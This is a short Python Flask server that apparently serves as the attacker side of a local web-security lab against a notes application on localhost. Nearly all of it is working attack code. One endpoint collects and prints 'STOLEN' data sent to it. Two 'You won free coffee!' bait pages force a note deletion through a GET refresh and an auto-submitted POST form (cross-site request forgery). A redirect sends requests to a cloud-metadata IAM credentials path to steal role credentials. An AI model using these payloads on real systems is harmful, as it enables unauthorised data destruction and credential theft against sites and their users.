from flask import Flask, request

app = Flask(__name__)
TARGET = "https://localhost:5443"

@app.get("/collect")
def collect():
    print("STOLEN:", request.args.get("d", "")[:200], flush=True)
    return "", 204

@app.get("/prize")
def prize_get():
    return (f'<meta http-equiv="refresh" '
            f'content="0; url={TARGET}/notes/3/delete">'
            '<h1>You won free coffee!</h1>')

@app.get("/prize2")
def prize_post():
    return (f'<form id="f" method="post" action="{TARGET}/notes/3/delete">'
            '</form><script>document.getElementById("f").submit()</script>'
            '<h1>You won free coffee!</h1>')

@app.get("/news")
def news():
    return "<title>Office plants are back on floor 3</title>"

@app.get("/jump")
def jump():
    meta = "http://127.0.0.1:6077/latest/meta-data/iam/"
    target = meta + "security-credentials/corkboard-role"
    return "", 302, {"Location": target}

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=6066)
